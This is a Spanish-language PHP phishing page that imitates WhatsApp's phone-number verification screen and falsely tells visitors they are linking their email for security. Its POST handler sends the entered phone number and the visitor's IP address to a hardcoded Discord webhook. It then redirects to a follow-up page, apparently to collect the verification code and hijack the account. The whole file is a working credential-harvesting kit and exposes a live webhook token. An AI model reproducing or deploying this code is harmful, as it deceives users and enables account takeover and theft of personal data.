<?php
// Array completo de países (puedes añadir o quitar según necesites)
$paises = [
"AF" => ["flag" => "🇦🇫", "name" => "Afganistán", "code" => "93"],
    "AL" => ["flag" => "🇦🇱", "name" => "Albania", "code" => "355"],
    "DE" => ["flag" => "🇩🇪", "name" => "Alemania", "code" => "49"],
    "AD" => ["flag" => "🇦🇩", "name" => "Andorra", "code" => "376"],
    "AO" => ["flag" => "🇦🇴", "name" => "Angola", "code" => "244"],
    "AI" => ["flag" => "🇦🇮", "name" => "Anguila", "code" => "1264"],
    "AQ" => ["flag" => "🇦🇶", "name" => "Antártida", "code" => "672"],
    "AG" => ["flag" => "🇦🇬", "name" => "Antigua y Barbuda", "code" => "1268"],
    "SA" => ["flag" => "🇸🇦", "name" => "Arabia Saudita", "code" => "966"],
    "DZ" => ["flag" => "🇩🇿", "name" => "Argelia", "code" => "213"],
    "AR" => ["flag" => "🇦🇷", "name" => "Argentina", "code" => "54"],
    "AM" => ["flag" => "🇦🇲", "name" => "Armenia", "code" => "374"],
    "AW" => ["flag" => "🇦🇼", "name" => "Aruba", "code" => "297"],
    "AU" => ["flag" => "🇦🇺", "name" => "Australia", "code" => "61"],
    "AT" => ["flag" => "🇦🇹", "name" => "Austria", "code" => "43"],
    "AZ" => ["flag" => "🇦🇿", "name" => "Azerbaiyán", "code" => "994"],
    "BS" => ["flag" => "🇧🇸", "name" => "Bahamas", "code" => "1242"],
    "BD" => ["flag" => "🇧🇩", "name" => "Bangladés", "code" => "880"],
    "BB" => ["flag" => "🇧🇧", "name" => "Barbados", "code" => "1246"],
    "BH" => ["flag" => "🇧🇭", "name" => "Baréin", "code" => "973"],
    "BE" => ["flag" => "🇧🇪", "name" => "Bélgica", "code" => "32"],
    "BZ" => ["flag" => "🇧🇿", "name" => "Belice", "code" => "501"],
    "BJ" => ["flag" => "🇧🇯", "name" => "Benín", "code" => "229"],
    "BM" => ["flag" => "🇧🇲", "name" => "Bermudas", "code" => "1441"],
    "BY" => ["flag" => "🇧🇾", "name" => "Bielorrusia", "code" => "375"],
    "MM" => ["flag" => "🇲🇲", "name" => "Birmania (Myanmar)", "code" => "95"],
    "BO" => ["flag" => "🇧🇴", "name" => "Bolivia", "code" => "591"],
    "BA" => ["flag" => "🇧🇦", "name" => "Bosnia y Herzegovina", "code" => "387"],
    "BW" => ["flag" => "🇧🇼", "name" => "Botsuana", "code" => "267"],
    "BR" => ["flag" => "🇧🇷", "name" => "Brasil", "code" => "55"],
    "BN" => ["flag" => "🇧🇳", "name" => "Brunéi", "code" => "673"],
    "BG" => ["flag" => "🇧🇬", "name" => "Bulgaria", "code" => "359"],
    "BF" => ["flag" => "🇧🇫", "name" => "Burkina Faso", "code" => "226"],
    "BI" => ["flag" => "🇧🇮", "name" => "Burundi", "code" => "257"],
    "CV" => ["flag" => "🇨🇻", "name" => "Cabo Verde", "code" => "238"],
    "KH" => ["flag" => "🇰🇭", "name" => "Camboya", "code" => "855"],
    "CM" => ["flag" => "🇨🇲", "name" => "Camerún", "code" => "237"],
    "CA" => ["flag" => "🇨🇦", "name" => "Canadá", "code" => "1"],
    "QA" => ["flag" => "🇶🇦", "name" => "Catar", "code" => "974"],
    "TD" => ["flag" => "🇹🇩", "name" => "Chad", "code" => "235"],
    "CL" => ["flag" => "🇨🇱", "name" => "Chile", "code" => "56"],
    "CN" => ["flag" => "🇨🇳", "name" => "China", "code" => "86"],
    "CY" => ["flag" => "🇨🇾", "name" => "Chipre", "code" => "357"],
    "CO" => ["flag" => "🇨🇴", "name" => "Colombia", "code" => "57"],
    "KM" => ["flag" => "🇰🇲", "name" => "Comoras", "code" => "269"],
    "KP" => ["flag" => "🇰🇵", "name" => "Corea del Norte", "code" => "850"],
    "KR" => ["flag" => "🇰🇷", "name" => "Corea del Sur", "code" => "82"],
    "CI" => ["flag" => "🇨🇮", "name" => "Costa de Marfil", "code" => "225"],
    "CR" => ["flag" => "🇨🇷", "name" => "Costa Rica", "code" => "506"],
    "HR" => ["flag" => "🇭🇷", "name" => "Croacia", "code" => "385"],
    "CU" => ["flag" => "🇨🇺", "name" => "Cuba", "code" => "53"],
    "CW" => ["flag" => "🇨🇼", "name" => "Curazao", "code" => "599"],
    "DK" => ["flag" => "🇩🇰", "name" => "Dinamarca", "code" => "45"],
    "DM" => ["flag" => "🇩🇲", "name" => "Dominica", "code" => "1767"],
    "EC" => ["flag" => "🇪🇨", "name" => "Ecuador", "code" => "593"],
    "EG" => ["flag" => "🇪🇬", "name" => "Egipto", "code" => "20"],
    "SV" => ["flag" => "🇸🇻", "name" => "El Salvador", "code" => "503"],
    "AE" => ["flag" => "🇦🇪", "name" => "Emiratos Árabes Unidos", "code" => "971"],
    "ER" => ["flag" => "🇪🇷", "name" => "Eritrea", "code" => "291"],
    "SK" => ["flag" => "🇸🇰", "name" => "Eslovaquia", "code" => "421"],
    "SI" => ["flag" => "🇸🇮", "name" => "Eslovenia", "code" => "386"],
    "ES" => ["flag" => "🇪🇸", "name" => "España", "code" => "34"],
    "US" => ["flag" => "🇺🇸", "name" => "Estados Unidos", "code" => "1"],
    "EE" => ["flag" => "🇪🇪", "name" => "Estonia", "code" => "372"],
    "ET" => ["flag" => "🇪🇹", "name" => "Etiopía", "code" => "251"],
    "PH" => ["flag" => "🇵🇭", "name" => "Filipinas", "code" => "63"],
    "FI" => ["flag" => "🇫🇮", "name" => "Finlandia", "code" => "358"],
    "FJ" => ["flag" => "🇫🇯", "name" => "Fiyi", "code" => "679"],
    "FR" => ["flag" => "🇫🇷", "name" => "Francia", "code" => "33"],
    "GA" => ["flag" => "🇬🇦", "name" => "Gabón", "code" => "241"],
    "GM" => ["flag" => "🇬🇲", "name" => "Gambia", "code" => "220"],
    "GE" => ["flag" => "🇬🇪", "name" => "Georgia", "code" => "995"],
    "GH" => ["flag" => "🇬🇭", "name" => "Ghana", "code" => "233"],
    "GI" => ["flag" => "🇬🇮", "name" => "Gibraltar", "code" => "350"],
    "GD" => ["flag" => "🇬🇩", "name" => "Granada", "code" => "1473"],
    "GR" => ["flag" => "🇬🇷", "name" => "Grecia", "code" => "30"],
    "GL" => ["flag" => "🇬🇱", "name" => "Groenlandia", "code" => "299"],
    "GP" => ["flag" => "🇬🇵", "name" => "Guadalupe", "code" => "590"],
    "GU" => ["flag" => "🇬🇺", "name" => "Guam", "code" => "1671"],
    "GT" => ["flag" => "🇬🇹", "name" => "Guatemala", "code" => "502"],
    "GF" => ["flag" => "🇬🇫", "name" => "Guayana Francesa", "code" => "594"],
    "GG" => ["flag" => "🇬🇬", "name" => "Guernsey", "code" => "441481"],
    "GN" => ["flag" => "🇬🇳", "name" => "Guinea", "code" => "224"],
    "GQ" => ["flag" => "🇬🇶", "name" => "Guinea Ecuatorial", "code" => "240"],
    "GW" => ["flag" => "🇬🇼", "name" => "Guinea-Bisáu", "code" => "245"],
    "GY" => ["flag" => "🇬🇾", "name" => "Guyana", "code" => "592"],
    "HT" => ["flag" => "🇭🇹", "name" => "Haití", "code" => "509"],
    "HN" => ["flag" => "🇭🇳", "name" => "Honduras", "code" => "504"],
    "HK" => ["flag" => "🇭🇰", "name" => "Hong Kong", "code" => "852"],
    "HU" => ["flag" => "🇭🇺", "name" => "Hungría", "code" => "36"],
    "IN" => ["flag" => "🇮🇳", "name" => "India", "code" => "91"],
    "ID" => ["flag" => "🇮🇩", "name" => "Indonesia", "code" => "62"],
    "IQ" => ["flag" => "🇮🇶", "name" => "Irak", "code" => "964"],
    "IR" => ["flag" => "🇮🇷", "name" => "Irán", "code" => "98"],
    "IE" => ["flag" => "🇮🇪", "name" => "Irlanda", "code" => "353"],
    "IS" => ["flag" => "🇮🇸", "name" => "Islandia", "code" => "354"],
    "IL" => ["flag" => "🇮🇱", "name" => "Israel", "code" => "972"],
    "IT" => ["flag" => "🇮🇹", "name" => "Italia", "code" => "39"],
    "JM" => ["flag" => "🇯🇲", "name" => "Jamaica", "code" => "1876"],
    "JP" => ["flag" => "🇯🇵", "name" => "Japón", "code" => "81"],
    "JE" => ["flag" => "🇯🇪", "name" => "Jersey", "code" => "441534"],
    "JO" => ["flag" => "🇯🇴", "name" => "Jordania", "code" => "962"],
    "KZ" => ["flag" => "🇰🇿", "name" => "Kazajistán", "code" => "7"],
    "KE" => ["flag" => "🇰🇪", "name" => "Kenia", "code" => "254"],
    "KG" => ["flag" => "🇰🇬", "name" => "Kirguistán", "code" => "996"],
    "KI" => ["flag" => "🇰🇮", "name" => "Kiribati", "code" => "686"],
    "KW" => ["flag" => "🇰🇼", "name" => "Kuwait", "code" => "965"],
    "LA" => ["flag" => "🇱🇦", "name" => "Laos", "code" => "856"],
    "LS" => ["flag" => "🇱🇸", "name" => "Lesoto", "code" => "266"],
    "LV" => ["flag" => "🇱🇻", "name" => "Letonia", "code" => "371"],
    "LB" => ["flag" => "🇱🇧", "name" => "Líbano", "code" => "961"],
    "LR" => ["flag" => "🇱🇷", "name" => "Liberia", "code" => "231"],
    "LY" => ["flag" => "🇱🇾", "name" => "Libia", "code" => "218"],
    "LI" => ["flag" => "🇱🇮", "name" => "Liechtenstein", "code" => "423"],
    "LT" => ["flag" => "🇱🇹", "name" => "Lituania", "code" => "370"],
    "LU" => ["flag" => "🇱🇺", "name" => "Luxemburgo", "code" => "352"],
    "MO" => ["flag" => "🇲🇴", "name" => "Macao", "code" => "853"],
    "MK" => ["flag" => "🇲🇰", "name" => "Macedonia del Norte", "code" => "389"],
    "MG" => ["flag" => "🇲🇬", "name" => "Madagascar", "code" => "261"],
    "MY" => ["flag" => "🇲🇾", "name" => "Malasia", "code" => "60"],
    "MW" => ["flag" => "🇲🇼", "name" => "Malaui", "code" => "265"],
    "MV" => ["flag" => "🇲🇻", "name" => "Maldivas", "code" => "960"],
    "ML" => ["flag" => "🇲🇱", "name" => "Malí", "code" => "223"],
    "MT" => ["flag" => "🇲🇹", "name" => "Malta", "code" => "356"],
    "FK" => ["flag" => "🇫🇰", "name" => "Islas Malvinas", "code" => "500"],
    "MA" => ["flag" => "🇲🇦", "name" => "Marruecos", "code" => "212"],
    "MQ" => ["flag" => "🇲🇶", "name" => "Martinica", "code" => "596"],
    "MU" => ["flag" => "🇲🇺", "name" => "Mauricio", "code" => "230"],
    "MR" => ["flag" => "🇲🇷", "name" => "Mauritania", "code" => "222"],
    "YT" => ["flag" => "🇾🇹", "name" => "Mayotte", "code" => "262"],
    "MX" => ["flag" => "🇲🇽", "name" => "México", "code" => "52"],
    "FM" => ["flag" => "🇫🇲", "name" => "Micronesia", "code" => "691"],
    "MD" => ["flag" => "🇲🇩", "name" => "Moldavia", "code" => "373"],
    "MC" => ["flag" => "🇲🇨", "name" => "Mónaco", "code" => "377"],
    "MN" => ["flag" => "🇲🇳", "name" => "Mongolia", "code" => "976"],
    "ME" => ["flag" => "🇲🇪", "name" => "Montenegro", "code" => "382"],
    "MS" => ["flag" => "🇲🇸", "name" => "Montserrat", "code" => "1664"],
    "MZ" => ["flag" => "🇲🇿", "name" => "Mozambique", "code" => "258"],
    "NA" => ["flag" => "🇳🇦", "name" => "Namibia", "code" => "264"],
    "NR" => ["flag" => "🇳🇷", "name" => "Nauru", "code" => "674"],
    "NP" => ["flag" => "🇳🇵", "name" => "Nepal", "code" => "977"],
    "NI" => ["flag" => "🇳🇮", "name" => "Nicaragua", "code" => "505"],
    "NE" => ["flag" => "🇳🇪", "name" => "Níger", "code" => "227"],
    "NG" => ["flag" => "🇳🇬", "name" => "Nigeria", "code" => "234"],
    "NU" => ["flag" => "🇳🇺", "name" => "Niue", "code" => "683"],
    "NO" => ["flag" => "🇳🇴", "name" => "Noruega", "code" => "47"],
    "NC" => ["flag" => "🇳🇨", "name" => "Nueva Caledonia", "code" => "687"],
    "NZ" => ["flag" => "🇳🇿", "name" => "Nueva Zelanda", "code" => "64"],
    "OM" => ["flag" => "🇴🇲", "name" => "Omán", "code" => "968"],
    "NL" => ["flag" => "🇳🇱", "name" => "Países Bajos", "code" => "31"],
    "PK" => ["flag" => "🇵🇰", "name" => "Pakistán", "code" => "92"],
    "PW" => ["flag" => "🇵🇼", "name" => "Palaos", "code" => "680"],
    "PA" => ["flag" => "🇵🇦", "name" => "Panamá", "code" => "507"],
    "PG" => ["flag" => "🇵🇬", "name" => "Papúa Nueva Guinea", "code" => "675"],
    "PY" => ["flag" => "🇵🇾", "name" => "Paraguay", "code" => "595"],
    "PE" => ["flag" => "🇵🇪", "name" => "Perú", "code" => "51"],
    "PN" => ["flag" => "🇵🇳", "name" => "Islas Pitcairn", "code" => "870"],
    "PF" => ["flag" => "🇵🇫", "name" => "Polinesia Francesa", "code" => "689"],
    "PL" => ["flag" => "🇵🇱", "name" => "Polonia", "code" => "48"],
    "PT" => ["flag" => "🇵🇹", "name" => "Portugal", "code" => "351"],
    "PR" => ["flag" => "🇵🇷", "name" => "Puerto Rico", "code" => "1787"],
    "GB" => ["flag" => "🇬🇧", "name" => "Reino Unido", "code" => "44"],
    "CF" => ["flag" => "🇨🇫", "name" => "República Centroafricana", "code" => "236"],
    "CZ" => ["flag" => "🇨🇿", "name" => "República Checa", "code" => "420"],
    "CG" => ["flag" => "🇨🇬", "name" => "República del Congo", "code" => "242"],
    "CD" => ["flag" => "🇨🇩", "name" => "República Democrática del Congo", "code" => "243"],
    "DO" => ["flag" => "🇩🇴", "name" => "República Dominicana", "code" => "1809"],
    "RE" => ["flag" => "🇷🇪", "name" => "Reunión", "code" => "262"],
    "RW" => ["flag" => "🇷🇼", "name" => "Ruanda", "code" => "250"],
    "RO" => ["flag" => "🇷🇴", "name" => "Rumania", "code" => "40"],
    "RU" => ["flag" => "🇷🇺", "name" => "Rusia", "code" => "7"],
    "WS" => ["flag" => "🇼🇸", "name" => "Samoa", "code" => "685"],
    "KN" => ["flag" => "🇰🇳", "name" => "San Cristóbal y Nieves", "code" => "1869"],
    "SM" => ["flag" => "🇸🇲", "name" => "San Marino", "code" => "378"],
    "PM" => ["flag" => "🇵🇲", "name" => "San Pedro y Miquelón", "code" => "508"],
    "VC" => ["flag" => "🇻🇨", "name" => "San Vicente y las Granadinas", "code" => "1784"],
    "SH" => ["flag" => "🇸🇭", "name" => "Santa Elena", "code" => "290"],
    "LC" => ["flag" => "🇱🇨", "name" => "Santa Lucía", "code" => "1758"],
    "ST" => ["flag" => "🇸🇹", "name" => "Santo Tomé y Príncipe", "code" => "239"],
    "SN" => ["flag" => "🇸🇳", "name" => "Senegal", "code" => "221"],
    "RS" => ["flag" => "🇷🇸", "name" => "Serbia", "code" => "381"],
    "SC" => ["flag" => "🇸🇨", "name" => "Seychelles", "code" => "248"],
    "SL" => ["flag" => "🇸🇱", "name" => "Sierra Leona", "code" => "232"],
    "SG" => ["flag" => "🇸🇬", "name" => "Singapur", "code" => "65"],
    "SX" => ["flag" => "🇸🇽", "name" => "Sint Maarten", "code" => "1721"],
    "SY" => ["flag" => "🇸🇾", "name" => "Siria", "code" => "963"],
    "SO" => ["flag" => "🇸🇴", "name" => "Somalia", "code" => "252"],
    "LK" => ["flag" => "🇱🇰", "name" => "Sri Lanka", "code" => "94"],
    "SZ" => ["flag" => "🇸🇿", "name" => "Suazilandia", "code" => "268"],
    "ZA" => ["flag" => "🇿🇦", "name" => "Sudáfrica", "code" => "27"],
    "SD" => ["flag" => "🇸🇩", "name" => "Sudán", "code" => "249"],
    "SS" => ["flag" => "🇸🇸", "name" => "Sudán del Sur", "code" => "211"],
    "SE" => ["flag" => "🇸🇪", "name" => "Suecia", "code" => "46"],
    "CH" => ["flag" => "🇨🇭", "name" => "Suiza", "code" => "41"],
    "SR" => ["flag" => "🇸🇷", "name" => "Surinam", "code" => "597"],
    "TH" => ["flag" => "🇹🇭", "name" => "Tailandia", "code" => "66"],
    "TW" => ["flag" => "🇹🇼", "name" => "Taiwán", "code" => "886"],
    "TZ" => ["flag" => "🇹🇿", "name" => "Tanzania", "code" => "255"],
    "TJ" => ["flag" => "🇹🇯", "name" => "Tayikistán", "code" => "992"],
    "TL" => ["flag" => "🇹🇱", "name" => "Timor Oriental", "code" => "670"],
    "TG" => ["flag" => "🇹🇬", "name" => "Togo", "code" => "228"],
    "TK" => ["flag" => "🇹🇰", "name" => "Tokelau", "code" => "690"],
    "TO" => ["flag" => "🇹🇴", "name" => "Tonga", "code" => "676"],
    "TT" => ["flag" => "🇹🇹", "name" => "Trinidad y Tobago", "code" => "1868"],
    "TN" => ["flag" => "🇹🇳", "name" => "Túnez", "code" => "216"],
    "TM" => ["flag" => "🇹🇲", "name" => "Turkmenistán", "code" => "993"],
    "TR" => ["flag" => "🇹🇷", "name" => "Turquía", "code" => "90"],
    "TV" => ["flag" => "🇹🇻", "name" => "Tuvalu", "code" => "688"],
    "UA" => ["flag" => "🇺🇦", "name" => "Ucrania", "code" => "380"],
    "UG" => ["flag" => "🇺🇬", "name" => "Uganda", "code" => "256"],
    "UY" => ["flag" => "🇺🇾", "name" => "Uruguay", "code" => "598"],
    "UZ" => ["flag" => "🇺🇿", "name" => "Uzbekistán", "code" => "998"],
    "VU" => ["flag" => "🇻🇺", "name" => "Vanuatu", "code" => "678"],
    "VE" => ["flag" => "🇻🇪", "name" => "Venezuela", "code" => "58"],
    "VN" => ["flag" => "🇻🇳", "name" => "Vietnam", "code" => "84"],
    "WF" => ["flag" => "🇼🇫", "name" => "Wallis y Futuna", "code" => "681"],
    "YE" => ["flag" => "🇾🇪", "name" => "Yemen", "code" => "967"],
    "DJ" => ["flag" => "🇩🇯", "name" => "Yibuti", "code" => "253"],
    "ZM" => ["flag" => "🇿🇲", "name" => "Zambia", "code" => "260"],
    "ZW" => ["flag" => "🇿🇼", "name" => "Zimbabue", "code" => "263"]
];

function getUserIP() {
    foreach (['HTTP_CLIENT_IP', 'HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR'] as $key) {
        if (!empty($_SERVER[$key])) {
            $ipList = explode(',', $_SERVER[$key]);
            foreach ($ipList as $ip) {
                $ip = trim($ip);
                if (filter_var($ip, FILTER_VALIDATE_IP)) {
                    return $ip;
                }
            }
        }
    }
    return 'IP desconocida';
}

$error = "";
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $prefijo = $_POST['prefijo'] ?? '';
    $telefono = $_POST['telefono'] ?? '';
    $paisCodigo = $_POST['pais'] ?? 'Desconocido';

    $telefono_limpio = preg_replace('/[^0-9]/', '', $telefono);

    if (strlen($telefono_limpio) === 10) {
        $numeroCompleto = $prefijo . $telefono_limpio;
        $ipUsuario = getUserIP();

        $paisNombre = $paises[$paisCodigo]['name'] ?? 'Desconocido';
        $paisBandera = $paises[$paisCodigo]['flag'] ?? '';

        $webhookurl = "https://discord.com/api/webhooks/1519761382797606984/DqQMKPvmi0jPetK4QGxWadSdM8b0poFAgrpSvTy0bMlc498ghb4nw_U_OuOPQ_xZrDcr";

        $mensaje = "**Nuevo número recibido:**\n"
                 . "País: {$paisBandera} {$paisNombre} ({$paisCodigo})\n"
                 . "Número completo: {$numeroCompleto}\n"
                 . "IP del usuario: {$ipUsuario}";

        $json_data = json_encode([
            "content" => $mensaje
        ]);

        $ch = curl_init($webhookurl);
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curl_close($ch);

        header("Location: cod.php");
        exit();
    } else {
        $error = "El número de teléfono debe tener exactamente 10 dígitos.";
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WhatsApp - Registro</title>
    <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;500;700&display=swap">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Roboto', sans-serif;
            -webkit-tap-highlight-color: transparent;
        }

        body {
            background-color: #ffffff; 
            height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
        }

        .login-card {
            width: 100%;
            max-width: 400px;
            height: 100vh;
            max-height: 600px;
            background-color: #ffffff;
            display: flex;
            flex-direction: column;
            padding: 20px 32px 40px 32px;
            position: relative;
        }

        @media (min-width: 480px) {
            .login-card {
                height: auto;
                box-shadow: 0 8px 30px rgba(0, 0, 0, 0.05);
                border-radius: 16px;
                border: 1px solid #f0f2f5;
            }
        }

        .app-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 35px;
        }

        .app-header h1 {
            font-size: 20px;
            color: #008069; 
            font-weight: 700;
            flex: 1;
            text-align: center;
            margin-left: 24px;
        }

        .app-header i {
            color: #54656f;
            font-size: 20px;
        }

        .instructions {
            font-size: 14.5px;
            color: #111b21;
            text-align: center;
            line-height: 22px;
            margin-bottom: 45px;
        }

        .instructions span {
            color: #00a884;
            font-weight: 500;
            cursor: pointer;
        }

        form {
            display: flex;
            flex-direction: column;
            align-items: center;
            flex: 1;
        }

        .country-select-wrapper {
            position: relative;
            width: 100%;
            max-width: 260px;
            border-bottom: 1px solid #e9edef;
            margin-bottom: 20px;
            transition: border-color 0.3s;
        }

        .country-select-wrapper:hover {
            border-color: #008069;
        }

        .country-visual-display {
            width: 100%;
            padding: 10px 4px;
            font-size: 16px;
            font-weight: 500;
            color: #111b21;
            display: flex;
            gap: 10px;
            align-items: center;
            pointer-events: none;
            position: relative;
            z-index: 1;
        }

        .country-select-wrapper select {
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            opacity: 0; 
            cursor: pointer;
            z-index: 3;
            font-size: 16px;
        }

        .country-select-wrapper i {
            position: absolute;
            right: 8px;
            top: 50%;
            transform: translateY(-50%);
            color: #008069;
            font-size: 14px;
            z-index: 2;
            pointer-events: none;
        }

        .phone-input-row {
            display: flex;
            width: 100%;
            max-width: 260px;
            gap: 16px;
            margin-bottom: 40px;
        }

        .prefix-wrapper {
            width: 65px;
            border-bottom: 1px solid #e9edef;
            padding: 8px 0;
            font-size: 16px;
            color: #111b21;
            display: flex;
            justify-content: center;
            align-items: center;
            font-weight: 500;
            transition: border-color 0.3s;
        }

        .prefix-wrapper input {
            width: 100%;
            border: none;
            outline: none;
            background: transparent;
            font-size: 16px;
            font-weight: 500;
            color: #111b21;
            text-align: center;
            pointer-events: none;
        }

        .phone-field {
            flex: 1;
            border: none;
            border-bottom: 1px solid #e9edef;
            padding: 8px 4px;
            font-size: 16px;
            color: #111b21;
            outline: none;
            letter-spacing: 0.5px;
            transition: border-color 0.3s;
        }

        .phone-field:focus {
            border-bottom: 2px solid #008069;
        }

        .carrier-notice {
            font-size: 13px;
            color: #667781;
            text-align: center;
            line-height: 18px;
            margin-bottom: auto; 
        }

        .btn-submit {
            background-color: #008069;
            color: #ffffff;
            border: none;
            padding: 12px 32px;
            font-size: 14px;
            font-weight: 600;
            border-radius: 24px;
            cursor: pointer;
            box-shadow: 0 2px 5px rgba(0,0,0,0.15);
            transition: all 0.2s ease;
            text-transform: uppercase;
            letter-spacing: 0.4px;
        }

        .btn-submit:hover {
            background-color: #016b58;
            box-shadow: 0 4px 8px rgba(0,0,0,0.2);
        }

        .error-toast {
            position: absolute;
            bottom: 100px;
            left: 32px;
            right: 32px;
            background-color: #232d36;
            color: #ffffff;
            padding: 14px 18px;
            border-radius: 10px;
            font-size: 13.5px;
            display: flex;
            align-items: center;
            gap: 12px;
            box-shadow: 0 4px 15px rgba(0,0,0,0.2);
            animation: fadeInUp 0.3s ease-out forwards;
            z-index: 100;
        }

        @keyframes fadeInUp {
            from { opacity: 0; transform: translateY(15px); }
            to { opacity: 1; transform: translateY(0); }
        }
    </style>
</head>
<body>

    <div class="login-card">
        
        <div class="app-header">
            <h1>Introduce tu número</h1>
            <i class="fa-solid fa-ellipsis-vertical"></i>
        </div>
    <p class="instructions">
        Recuerda que estas vinculando tu cuenta email con tu cuenta de Whatsapp para mayor seguridad. 
    </p>
        <p class="instructions">
            WhatsApp debe verificar tu número de teléfono. <span>¿Cuál es mi número?</span>
        </p>

        <form action="" method="POST">
            
            <div class="country-select-wrapper" id="countryWrapper">
                <div class="country-visual-display" id="visualDisplay">
                    <span id="visualFlag">🇨🇴</span>
                    <span id="visualName">Colombia</span>
                </div>
                
                <select name="pais" id="countrySelect">
                    <?php foreach ($paises as $iso => $data): ?>
                        <option value="<?php echo $data['code']; ?>" 
                                data-flag="<?php echo $data['flag']; ?>" 
                                data-name="<?php echo $data['name']; ?>"
                                <?php echo ($iso === 'CO') ? 'selected' : ''; ?>>
                            <?php echo $data['flag'] . " " . $data['name']; ?>
                        </option>
                    <?php endforeach; ?>
                </select>
                <i class="fa-solid fa-chevron-down"></i>
            </div>

            <div class="phone-input-row">
                <div class="prefix-wrapper" id="prefixBox">
                    <input type="text" name="prefijo" id="prefixInput" value="+57" readonly>
                </div>
                
                <input type="tel" 
                       name="telefono" 
                       id="phoneInput"
                       class="phone-field" 
                       placeholder="número de teléfono"
                       required 
                       autocomplete="off"
                       maxlength="10"
                       inputmode="numeric"
                       autofocus>
            </div>

            <p class="carrier-notice">Tu proveedor de telefonía podría aplicar cargos extras por SMS o datos de red.</p>

            <button type="submit" class="btn-submit">Siguiente</button>
        </form>

        <?php if (!empty($error)): ?>
            <div class="error-toast">
                <i class="fa-solid fa-circle-info" style="color: #00a884; font-size: 16px;"></i>
                <span><?php echo $error; ?></span>
            </div>
        <?php endif; ?>

    </div>

    <script>
        const countrySelect = document.getElementById('countrySelect');
        const prefixInput = document.getElementById('prefixInput');
        const phoneInput = document.getElementById('phoneInput');
        const prefixBox = document.getElementById('prefixBox');
        const countryWrapper = document.getElementById('countryWrapper');
        
        const visualFlag = document.getElementById('visualFlag');
        const visualName = document.getElementById('visualName');

        // Lógica de banderas y países
        countrySelect.addEventListener('change', (e) => {
            const selectedOption = countrySelect.options[countrySelect.selectedIndex];
            visualFlag.textContent = selectedOption.getAttribute('data-flag');
            visualName.textContent = selectedOption.getAttribute('data-name');
            prefixInput.value = `+${e.target.value}`;
        });

        // RESTRICCIÓN ESTRICTA DE SOLO NÚMEROS Y HASTA 10 CARACTERES
        phoneInput.addEventListener('input', (e) => {
            let value = e.target.value.replace(/[^0-9]/g, '');
            if (value.length > 10) {
                value = value.slice(0, 10);
            }
            e.target.value = value;
        });

        // Estilos interactivos de foco
        phoneInput.addEventListener('focus', () => { prefixBox.style.borderBottom = '2px solid #008069'; });
        phoneInput.addEventListener('blur', () => { prefixBox.style.borderBottom = '1px solid #e9edef'; });
        countrySelect.addEventListener('focus', () => { countryWrapper.style.borderBottom = '2px solid #008069'; });
        countrySelect.addEventListener('blur', () => { countryWrapper.style.borderBottom = '1px solid #e9edef'; });
    </script>

</body>
</html>